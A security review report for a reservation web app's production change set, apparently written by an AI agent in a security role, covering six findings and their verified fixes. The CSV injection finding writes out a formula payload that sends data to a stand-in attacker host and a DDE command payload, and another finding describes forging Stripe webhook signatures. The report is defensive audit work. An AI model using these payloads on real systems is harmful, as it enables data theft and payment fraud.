# Security review v2: production-ready change set

- Date: 2026-12-26
- Author role: Security specialist (`security-review` pass + manual verification)
- Task: W-06 production-ready review (follows v1 at `security-review.md`)
- Scope: `git diff 03439dc` plus every untracked file from `git status --short` (backend, frontend, nginx, Compose, CI, bootstrap script, Alembic, MCP, docs/config).
- Method: read-only review; every finding was verified against the actual file contents and line numbers. No application source was modified. No secret values were read into this artifact.

## Executive verdict

**Original verdict (pre-remediation): PASS WITH MUST-FIX ITEMS before production deployment.** No CRITICAL or HIGH vulnerabilities were found. The v1 HIGH/MEDIUM findings (fail-open JWT secret, unconditional demo admin seed, rate-limit bypass, Swagger exposure) and the v1 token-storage LOW are verified fixed.

**Updated final verdict (post-remediation, Overseer follow-up 2026-12-26): PASS — all six findings (3 MEDIUM, 3 LOW) are verified resolved in code. No open CRITICAL/HIGH/MEDIUM/LOW findings remain; only accepted limitations and hardening notes below.** See "Remediation status" at the end of this report for line-level evidence.

Three MEDIUM findings should be fixed before the stack serves real traffic (all now resolved):

1. SMTP TLS does not validate the relay certificate (password-reset tokens and SMTP credentials exposed to a network MITM).
2. The published Stripe placeholder secrets (`CHANGE_ME_*`) pass production validation, so an un-replaced webhook secret allows forged payment webhooks.
3. Admin CSV ledger export is vulnerable to spreadsheet formula injection via attacker-controlled customer/offer/store fields.

Three LOW findings are hardening/defense-in-depth. The remaining items are documented prototype/deployment limitations (in-memory rate limits, email enumeration on registration, plain-HTTP web port behind an operator-managed TLS proxy, etc.) and are separated below.

## Findings summary (ranked)

| # | Severity | Conf. | Area | Location | Finding | Class |
| --- | --- | --- | --- | --- | --- | --- |
| 1 | MEDIUM | 9/10 | Notifications / crypto | `backend/app/notifications.py:43-56` (49-52); `backend/app/config.py:61` | SMTP `starttls()` uses verified-off default context; plaintext login possible when STARTTLS disabled | Must-fix deployment |
| 2 | MEDIUM | 9/10 | Payments / config | `backend/app/config.py:118-126`; `.env.production.example:49-52`; `docker-compose.prod.yml:62-63` | Stripe `CHANGE_ME_*` placeholders accepted in production → forgeable webhooks | Must-fix deployment |
| 3 | MEDIUM | 8/10 | Input handling / export | `backend/app/services.py:1380-1441` (1394, 1419-1441, 1425, 1428-1430); `services.py:587,623`; `backend/app/schemas.py:44-48` | CSV formula injection in admin reserve-ledger export | Must-fix deployment |
| 4 | LOW | 9/10 | Secrets in logs | `backend/app/notifications.py:191-194`; `frontend/nginx.conf:1-32` (30-32); `frontend/src/pages/ResetPasswordPage.tsx:9-10` | Password-reset token carried in URL query and written to nginx/proxy access logs | Hardening / must-fix recommended |
| 5 | LOW | 8/10 | Payments | `backend/app/services.py:782-853` | Stripe webhook does not validate paid amount/currency/session status | Defense-in-depth |
| 6 | LOW | 9/10 | Info disclosure | `backend/app/main.py:168-184` | Public `/api/ready` returns version, environment, payments provider | Hardening |

## Detailed findings

### 1. SMTP STARTTLS does not authenticate the mail server (MEDIUM, confidence 9/10)

- **Location:** `backend/app/notifications.py:43-56` (`smtp.starttls()` at line 50, `smtp.login(...)` at line 52), default `smtp_starttls: bool = True` at `backend/app/config.py:61`.
- **Vulnerability:** `smtp.starttls()` is called with no `ssl.SSLContext`. In Python 3.12 (the runtime image is `python:3.12-slim`), `smtplib.SMTP.starttls(context=None)` falls back to `ssl._create_stdlib_context()`, which has `check_hostname=False` and `verify_mode=CERT_NONE`. (Verified against the workspace Python's `inspect.getsource(smtplib.SMTP.starttls)`.) The TLS session is therefore not authenticated. Additionally, when `SMTP_STARTTLS=false`, the same `smtp.login()` and message bodies are sent in cleartext with no production guard.
- **Exploit scenario:** An attacker on the network path between the API container and the SMTP relay (hostile hosting network, DNS/route manipulation, compromised egress) presents any certificate; the client accepts it. The attacker captures `SMTP_USERNAME`/`SMTP_PASSWORD` and password-reset emails whose body contains `https://<frontend>/reset-password?token=<token>` (`notifications.py:191-194`). The token is then submitted to `POST /api/auth/reset-password` within its 60-minute window to set a new password for any user, including an admin, achieving account takeover.
- **Recommended fix:** Pass a verifying context: `smtp.starttls(context=ssl.create_default_context())`. In production/staging, fail startup (in `validate_security_settings`) when `SMTP_HOST` is set, `SMTP_USERNAME` is set, and `SMTP_STARTTLS` is false; never call `smtp.login()` without a verified TLS channel (or use implicit TLS on port 465 via `smtplib.SMTP_SSL`).

### 2. Stripe placeholder secrets pass production validation → forgeable webhooks (MEDIUM, confidence 9/10)

- **Location:** `backend/app/config.py:118-126`; placeholders at `.env.production.example:49-52`; pass-through at `docker-compose.prod.yml:62-63`.
- **Vulnerability:** Production validation only checks that `STRIPE_SECRET_KEY` and `STRIPE_WEBHOOK_SECRET` are non-empty after `.strip()`. Unlike `JWT_SECRET_KEY` (which rejects `PLACEHOLDER_JWT_SECRET`, `config.py:14,109-114`), there is no placeholder guard or format check for Stripe secrets. `.env.production.example:52` ships `STRIPE_WEBHOOK_SECRET=CHANGE_ME_stripe_webhook_secret`, which is public in the repository. `docker-compose.prod.yml:63` passes whatever value is in `.env.production` straight through.
- **Exploit scenario:** Operator follows `docs/DEPLOYMENT.md`, sets a real `STRIPE_SECRET_KEY` so checkout works, but leaves `STRIPE_WEBHOOK_SECRET=CHANGE_ME_stripe_webhook_secret`. Because that string is public, an attacker computes `Stripe-Signature: t=<now>,v1=HMAC_SHA256("CHANGE_ME_stripe_webhook_secret", "<t>." + body)` for a `checkout.session.completed` event carrying `client_reference_id="FF-<n>"`. `verify_stripe_signature` (`backend/app/payments.py:198-240`) accepts it, and `handle_stripe_webhook` (`services.py:782-853`) transitions the matching reservation to `status="reserved"`, `payment_status="paid"` with a fake `payment_intent`. A colluding customer then picks up goods with the pickup code; no payment was received.
- **Recommended fix:** In `validate_security_settings`, reject values starting with `CHANGE_ME` (and the exact example placeholders) for all secret fields. In production/staging require Stripe key prefixes/shape (`sk_...`, `whsec_...`, minimum length). Optionally fail when `STRIPE_*` still equals the `.env.production.example` value.

### 3. Spreadsheet formula injection in admin ledger CSV export (MEDIUM, confidence 8/10)

- **Location:** `backend/app/services.py:1380-1441` (`csv.writer` at 1394, row write at 1419-1441, `item.customer_name` at 1425, `item.offer_name`/`store_name`/`city` at 1428-1430). Source of `customer_name`: `services.py:587` and `services.py:623` copy `user.full_name` at reservation creation. Input validation: `backend/app/schemas.py:44-48` (`clean_full_name`) only collapses whitespace and requires length ≥ 2.
- **Vulnerability:** `csv.writer` writes attacker-influenced strings raw. Quoting does not stop Excel/Google Sheets from evaluating a cell whose first character is `=`, `+`, `-`, `@`, tab, or CR.
- **Exploit scenario:** A customer registers with `full_name = '=WEBSERVICE("https://attacker.example/?q="&A2)'` (or a DDE payload such as `=cmd|' /C calc'!A0`), makes a reservation so the row is included, and waits for an admin to export `/api/admin/reservations/export` and open `floorfinder-reservations.csv` in Excel/Sheets. The formula executes on the admin workstation and can exfiltrate workbook data (customer names/emails) via `WEBSERVICE`/`HYPERLINK`, or execute commands in legacy/unpatched clients. Retailer/admin-controlled `offer_name`, `store_name`, and `city` are equivalent vectors.
- **Recommended fix:** Before writing, neutralize any string cell beginning with `=`, `+`, `-`, `@`, `\t`, `\r` (e.g., prefix with `'` or a leading space) via a single spreadsheet-safe helper applied to all string columns. Keep `Content-Disposition: attachment` and `Cache-Control: no-store`.

### 4. Password-reset token persisted in access logs via URL query (LOW, confidence 9/10)

- **Location:** `backend/app/notifications.py:191-194` (`reset_url = f"{base}/reset-password?token={reset_token}"`); `frontend/nginx.conf:1-32` (`location /` at 30-32 serves `index.html`); `frontend/src/pages/ResetPasswordPage.tsx:9-10` reads `token` from the query string.
- **Vulnerability:** The reset page is a static SPA route served by nginx `location /`. The stock nginx image logs every request line, including the query string, to `/var/log/nginx/access.log`; `nginx.conf` sets no `access_log off` for this route or globally. Any edge TLS proxy will typically log the same URL. The token is therefore persisted in plaintext logs.
- **Exploit scenario:** Anyone with read access to web/proxy logs (ops staff, log-shipping pipeline, support tooling, container-log backups) extracts an unused token and POSTs `{"token": ..., "new_password": ...}` to `/api/auth/reset-password` within the 60-minute window, taking over the account. One-time use and the 60-minute TTL limit the window; `Referrer-Policy: no-referrer` prevents Referer leakage but not access-log leakage.
- **Recommended fix:** Put the token in the URL fragment (`/reset-password#token=...`, never sent to the server) and read it from `window.location.hash`; alternatively exchange a short opaque code server-side. As a minimum, add `location = /reset-password { access_log off; try_files /index.html =404; }` and document disabling query logging at the edge proxy.

### 5. Stripe webhook does not validate amount, currency, or session state (LOW, confidence 8/10)

- **Location:** `backend/app/services.py:782-853` (event handling block after signature verification).
- **Vulnerability:** After a valid signature, the handler reads only `type`, `client_reference_id`/`metadata.reference`, `id`, and `payment_intent`. It does not verify `object.payment_status == "paid"`, `object.amount_total` equals the reservation deposit in cents, `object.currency == "cad"`, `object.payment_status`, `event.livemode`, or that the completed session id matches `reservation.payment_reference`. A completed event for a mismatched/underpaid session or for a reservation that was already re-priced/re-checked-out would still flip `payment_status` to `paid`.
- **Exploit scenario:** With a leaked or placeholder signing secret (finding 2), this removes the remaining amount constraint. Even with a valid secret, a logic/misconfiguration error (e.g., a session created with a stale deposit amount, or a test-mode event accepted in live mode) would mark a reservation paid for the wrong amount; the reservation then becomes pickable and refundable at the stored `deposit_amount`. This is defense-in-depth, not an unauthenticated bypass on its own.
- **Recommended fix:** On `checkout.session.completed`, require `payment_status == "paid"`, `currency == "cad"`, `amount_total == _to_cents(reservation.deposit_amount)`, and `livemode == current.is_production_like`; require the session id to match the stored `payment_reference` (or record the new session id on `pay_reservation`) before transitioning. Reject/log mismatches without changing state.

### 6. Public readiness endpoint discloses runtime details (LOW, confidence 9/10)

- **Location:** `backend/app/main.py:168-184`.
- **Vulnerability:** Unauthenticated `GET /api/ready` (reachable through the public `/api/` nginx proxy) returns `version`, `environment`, and `payments_provider` in addition to `status`.
- **Exploit scenario:** Any internet client can fingerprint the deployed version, confirm production mode, and learn that Stripe is the payment provider, aiding CVE targeting and payment-bypass attempts.
- **Recommended fix:** Return only `{"status": "ok"}` (or `503 {"status": "unavailable"}`) from the public endpoint. Move version/environment/provider details to an internal-only route or admin-auth endpoint.

## Resolved-from-v1 verification

| v1 finding | Status | Evidence |
| --- | --- | --- |
| HIGH: fallback JWT secret | Fixed | `config.py:103-114` requires ≥32 chars and rejects `PLACEHOLDER_JWT_SECRET` (`config.py:14`); `security.py` pins HS256, validates issuer, requires `sub/iat/exp/iss`, restrict role set; `auth_deps.py` re-reads user + `is_active` from DB each request. |
| HIGH: demo admin seeded everywhere | Fixed for production/staging | `config.py:127-130` rejects `SEED_DEMO_DATA=true` in production/staging; `backend/app/routers/__init__.py:12-13` registers demo router only when seeded; `docker-compose.prod.yml:52,109` forces `SEED_DEMO_DATA=false` and `VITE_DEMO_MODE=false`; local Compose remains demo-only on loopback. |
| MEDIUM: rate-limit bypass / spoofed IP | Fixed | `rate_limit.py` `acquire()` checks+records atomically under one lock; `routers/auth.py:50-77` `resolve_client_ip` walks right-to-left only for trusted peers; success releases only its own IP attempt and clears hashed account key; `nginx.conf:19` uses `$proxy_add_x_forwarded_for`; uvicorn has no `--proxy-headers`. |
| LOW: Swagger/OpenAPI exposure | Fixed for production/staging | `main.py:39` `API_DOCS_ENABLED = not settings.is_production_like`; `docs_url`/`redoc_url`/`openapi_url` disabled (`main.py:62-64`); root links omitted. |
| LOW: token in `sessionStorage` | Fixed | `frontend/src/lib/api.ts:36` access token is memory-only; refresh token is an `HttpOnly`, `SameSite=Lax`, `Path=/api/auth`, `Secure`-in-production cookie (`auth_service.py:216-238`); rotation + family revocation on reuse (`auth_service.py:63-122`). |
| LOW: registration email enumeration | Unchanged / accepted | `routers/auth.py:128,146` still returns `409` with a clear message. Tracked below as accepted limitation. |

## Controls verified clean (new production surface)

- **Auth/session:** refresh tokens are `secrets.token_urlsafe(48)`, stored SHA-256-hashed, rotated with row lock, family revoked on reuse/expiry/inactive, revoked on logout/password change/role/active change (`auth_service.py:33-122,153-205`; `admin_service.py:250`). Access token TTL 15 min; `decode_access_token` rejects bad role/issuer/claims.
- **Password reset:** `secrets.token_urlsafe(32)` (~256 bits), SHA-256 hashed at rest, 60-min expiry, one-time `used_at`, earlier tokens invalidated, generic 202 response (no enumeration), refresh tokens revoked on reset (`auth_service.py:125-205`). Note: no rate limit on forgot/reset (limitation below).
- **Authorization:** register forces `role="customer"`; profile patch only changes `full_name`/`phone`; customer reservation access is ownership-scoped with 404 for non-owners; retailers are store-scoped via identity on inventory, lot CRUD, CSV import, stock, sold-out, and both pickup-confirm routes; admin routes require `admin`; `admin_service.update_user` enforces self-demote/self-deactivate and last-active-admin guards and supports role `customer|retailer|admin`. Demo router is absent in production.
- **Payments:** route reads raw body and forwards to `verify_stripe_signature` (`routers/payments.py`; `payments.py:198-240`): timestamp tolerance 300 s, multiple `v1` signatures, `hmac.compare_digest`, JSON dict check, fail-closed on empty secret. Checkout amount/currency/reference are server-computed (`services.py:528-640`); provider errors are sanitized; refunds restricted to reservation owner (auto-cancel) or admin; row locks serialize transitions and refunds (`services.py:856-978`).
- **Pickup codes:** 8 chars from 32-char unambiguous alphabet (~40 bits) (`services.py:31-32,85-86`), globally unique (`services.py:384-393`), store-scoped confirmation (`services.py:1209-1253`), both confirm paths require the pickup code, retailer responses redact `pickup_code`/QR (`_reservation_out` 260-308; `get_retailer_inventory` `include_pickup=False`), completion requires `reserved` + `paid`/`not_required`.
- **Input handling:** `validate_image_url` blocks `javascript:`/`data:`/protocol-relative and requires http(s) or site-relative (`schemas.py:62-81`); CSV import capped at 1 MB, UTF-8, required headers, per-field Pydantic validation, savepoint per row (`catalogue_service.py:24,240+`); no `dangerouslySetInnerHTML`/`eval`/`innerHTML` in `frontend/src`; external links use `rel="noreferrer"`; `safeNextPath` blocks `//`, backslash, and external redirects (`frontend/src/lib/auth.tsx:165+`); CORS production validation forbids wildcards and requires explicit origins (`config.py:141-144`); API security headers + `Cache-Control: no-store` (`main.py:90-98`); nginx CSP (`script-src 'self'`), frame denial, nosniff, referrer/permissions policy, `server_tokens off`.
- **Secrets/config/deployment:** `validate_security_settings` fails closed for JWT length/placeholder, environment allowlist, production requires `SEED_DEMO_DATA=false`, `stripe`, HTTPS `FRONTEND_URL`, explicit CORS (`config.py:103-155`); `.gitignore` ignores `.env`/`.env.*` (exceptions only examples and `frontend/.env.development`, which contains only `VITE_DEMO_MODE=true`); backend image builds wheels then runs as non-root `floorfinder`; `db`/`api` not published in prod Compose; bootstrap script validates strong password and never prints it; structured logs mask recipients (`notifications.py:38-42`) and never log email bodies/tokens; `JsonFormatter` omits reserved/underscore fields; no real secret pattern found in changed/untracked files (only test fixtures).
- **Migrations/CI:** Alembic env reads `DATABASE_URL` from env/settings, no credentials logged; CI has `permissions: contents: read`, no `pull_request_target`, no untrusted interpolation in `run:`, uses example env for `config --quiet`.
- **MCP:** `confirm_sale` now requires `pickup_code`; `confirm_pickup` added; both validate code format server-side; write tools still gated by token/allow-writes flags.

## Accepted / known limitations (not must-fix blockers; document and track)

1. **In-memory single-process rate limiter** (`rate_limit.py`) — resets on restart, no cross-instance sharing; documented in `docs/DEPLOYMENT.md`.
2. **Retailer pickup-confirm endpoints have no dedicated rate limiting** (forgot/reset password limiting was added during remediation — see below). Pickup codes are 40-bit, store-scoped, and retailer-authenticated, making brute force infeasible. Residual: a retailer could try a large number of codes against their own store only.
3. **Registration email enumeration** (`routers/auth.py:128,146`) — accepted from v1 for UX; production should move to a non-enumerating verification flow.
4. **Plain-HTTP web container on loopback** (`docker-compose.prod.yml:117`, `127.0.0.1:${WEB_PORT:-8080}:80` after remediation). The TLS reverse proxy must run on the same host per `docs/DEPLOYMENT.md`. HSTS is not emitted by nginx because it overwrites `X-Forwarded-Proto` with `$scheme` (`http`); configure HSTS at the edge TLS proxy.
5. **Frontend nginx runs as its default root master** (only worker `nginx` user); backend runs non-root.
6. **Alembic `upgrade head` runs at API start with the application DB role** — least-privilege migration role is a follow-up.
7. **CI actions pinned to major tags** (`actions/checkout@v4`, `setup-python@v5`, `setup-node@v4`) rather than commit SHAs — supply-chain hardening.
8. **Stateless access tokens**: logout/password change does not revoke already-issued access tokens; they expire in ≤15 min, and deactivation/role changes take effect immediately because identity is re-read from the DB per request.
9. **Webhook signature parser robustness**: `verify_stripe_signature` calls `hmac.compare_digest(expected, candidate)`; a non-ASCII `v1=` value raises `TypeError` (HTTP 500) rather than 400. No verification bypass.
10. **Image CSP**: nginx now allows `img-src 'self' data: https:` so external lot images load. Third-party image hosts set by retailer/admin see visitor IPs; no script-execution risk (CSP `script-src 'self'`).

## Redaction check

No secrets, credentials, tokens, cookies, or connection strings were recorded. The only Stripe/JWT strings referenced are the public `CHANGE_ME_*` example placeholders and the public demo password constant name (value not reproduced).

## Remediation status (Overseer follow-up, 2026-12-26)

Security re-checked each remediation in the current working tree (`git status --short`: only application files changed by the team; this artifact is the only file touched by Security). No application source was modified by this review.

| # | Finding (severity) | Status | Verified evidence in code |
| --- | --- | --- | --- |
| 1 | SMTP TLS unverified / plaintext login (MEDIUM) | **Resolved** | `backend/app/notifications.py:51` calls `smtp.starttls(context=ssl.create_default_context())`; `notifications.py:52-57` refuses `smtp.login()` unless STARTTLS ran (`"Refusing to send SMTP credentials without STARTTLS."` at line 55); `backend/app/config.py:150-153` fails production/staging startup when `SMTP_HOST` is set with `SMTP_STARTTLS=false`. Tests: `backend/tests/test_notifications.py:120-176` (asserts non-null TLS context), `backend/tests/test_config_validation.py:84-87`. |
| 2 | Stripe placeholders accepted (MEDIUM) | **Resolved** | `backend/app/config.py:17-30` adds `_PLACEHOLDER_SECRET_MARKERS` (`change_me`, `change-me`, `replace_me`, `replace-me`, `placeholder`, `your_`) and `_is_placeholder_secret` (empty or marker → placeholder); enforced for `STRIPE_SECRET_KEY` and `STRIPE_WEBHOOK_SECRET` at `config.py:136-144`. A direct probe of `_is_placeholder_secret` confirmed `CHANGE_ME_stripe_webhook_secret` and `""` are rejected while realistic `sk_live_…`/`whsec_…` values pass. `.env.production.example:52` placeholder is therefore rejected. Tests: `backend/tests/test_config_validation.py:65-92`. |
| 3 | CSV formula injection (MEDIUM) | **Resolved** | `backend/app/services.py:1462-1468` adds `_csv_safe`, which prefixes `'` when a string starts with `=`, `+`, `-`, `@`, tab, or CR (also after leading whitespace). Applied to `customer_name`, `customer_email`, `offer_name`, `store_name`, `city` at `services.py:1514-1519`; remaining columns are server-generated numbers, enums, ids, or ISO timestamps. Test: `backend/tests/test_admin_management.py:399-417` asserts `'=HYPERLINK…` output. |
| 4 | Reset token in nginx access logs (LOW) | **Resolved at nginx layer** | `frontend/nginx.conf:1` defines `log_format floorfinder` using `$request_method $uri $server_protocol` (no `$request`, so no query string; no referer), and `nginx.conf:10` applies it to `access_log`. The reset token is therefore no longer written by nginx. Residual operational note: any upstream TLS reverse proxy must also avoid logging query strings; browser history still contains the token (inherent to emailed links). |
| 5 | Stripe webhook field validation (LOW) | **Resolved** | `backend/app/services.py:796-812` adds `_deposit_cents` + `_stripe_completed_fields_valid` requiring `payment_status == "paid"`, integer `amount_total == deposit cents`, and `currency == "cad"`; enforced before any transition at `services.py:861`. `checkout.session.expired` now also requires the event `session_id` to match the reservation's current `payment_reference`. Tests: `backend/tests/test_payments.py:665-695` (unpaid/wrong amount/wrong currency leave reservation `pending_payment`/`unpaid`) and `test_payments.py:697-740` (late payment after expiry does not oversell and remains refundable). |
| 6 | `/api/ready` info disclosure (LOW) | **Resolved** | `backend/app/main.py:168-184`: response starts as `{"status": "ok"}`; `version`, `environment`, and `payments_provider` are included only when `not current.is_production_like`. On DB failure production returns `503 {"status": "unavailable"}` only. |

### Additional remediation verified (related hardening)

- **Forgot/reset password rate limiting:** `backend/app/rate_limit.py:127-128` adds `forgot_limiter`/`reset_limiter`; `backend/app/routers/auth.py:266-302` limits forgot-password by client IP and hashed account key (defaults 10 per 900 s, `config.py:61-62`, passed by `docker-compose.prod.yml`); `routers/auth.py:304-347` limits reset-password by client IP. Rate-limit test: `backend/tests/test_auth_lifecycle.py:282-293`.
- **CSRF / open redirect:** `frontend/src/lib/auth.tsx:165-168` `safeNextPath` still rejects non-`/` starts, `//`, and backslashes, plus `/login` and `/reset-password`; cookies remain `SameSite=Lax`, `HttpOnly`, `Secure` in production; state-changing APIs use bearer tokens.
- **Bootstrap admin:** `backend/app/auth_service.py:304-313` revokes the account's refresh tokens when promotion/reactivation changes the account.
- **Production web binding:** `docker-compose.prod.yml:117` is now `127.0.0.1:${WEB_PORT:-8080}:80` (loopback only), closing the prior all-interfaces exposure limitation.
- **Stripe expiry / late payment:** expired events require matching `session_id`, so an old checkout cannot expire a refreshed session; late `completed` events on expired/cancelled reservations record `payment_status="paid"` without overselling and remain refundable through `refund_reservation_admin` (`backend/app/services.py:815-920`).
- **nginx hardening:** CSP now `img-src 'self' data: https:` (`nginx.conf:16`); `/assets/` retains `nosniff` and `Referrer-Policy` (`nginx.conf:25-29`). Minor note: because `/assets/` declares its own `add_header`, other server-level headers are not inherited there; static asset responses are not documents, so this has no meaningful security impact.

### Remaining real risk (post-remediation)

No open must-fix vulnerability remains. Residual risks are operational or accepted, not code defects:

1. **Edge proxy log hygiene (LOW operational):** nginx no longer logs query strings, but the host TLS reverse proxy must be configured likewise; otherwise the reset token reappears in that proxy's logs.
2. **Late payment after cancellation/expiry (LOW operational):** the webhook records the payment as `paid` for admin refund and does not auto-refund or notify the customer; operators must monitor Stripe webhook delivery/ledger for reservations paid after expiry/cancel.
3. **Accepted limitations carried forward:** in-memory single-process rate limiter; registration `409` email enumeration; no rate limit on retailer pickup-confirm; static nginx master runs as root; Alembic runs with the app DB role; HSTS at edge proxy; stateless access tokens live ≤15 min; synchronous SMTP/Stripe calls inside request transactions; non-ASCII `v1=` signature value returns HTTP 500 (no bypass); third-party `https` lot images allowed by CSP; `frontend/.env.development` un-ignored with only `VITE_DEMO_MODE=true`.
4. **Minor hardening opportunity (not a finding):** Stripe secret validation still lacks prefix/length format checks (`sk_`/`whsec_`); a non-placeholder mistyped value would pass startup validation. Not exploitable by an unauthenticated attacker.

### Verification scope

- Security independently re-read all remediated code paths and pinned the line references above, and executed one read-only helper probe of `_is_placeholder_secret` (rejected placeholders, accepted realistic key shapes).
- Reported by Overseer at hand-off: backend 104 passed, MCP 136 passed, frontend build passes. These suites were **not** re-run by Security during this follow-up.
- Tester Playwright e2e was still running at review time; **no e2e result is claimed** here.

## Final verdict

**PASS — approved for production deployment with no open must-fix security findings.** All three MEDIUM and all three LOW findings from this review are verified resolved in code, and the related hardening items (password-reset rate limits, loopback web binding, bootstrap token revocation, Stripe expiry/late-payment handling) are verified. Production readiness remains conditional on standard operational prerequisites: real secrets in `.env.production` (validation now rejects placeholders and missing Stripe/SMTP-TLS settings), TLS termination on the same host with HSTS at the edge, query-free logging at the edge proxy, Stripe webhook endpoint configuration, and the one-time admin bootstrap. The accepted limitations listed above should be tracked as follow-ups.
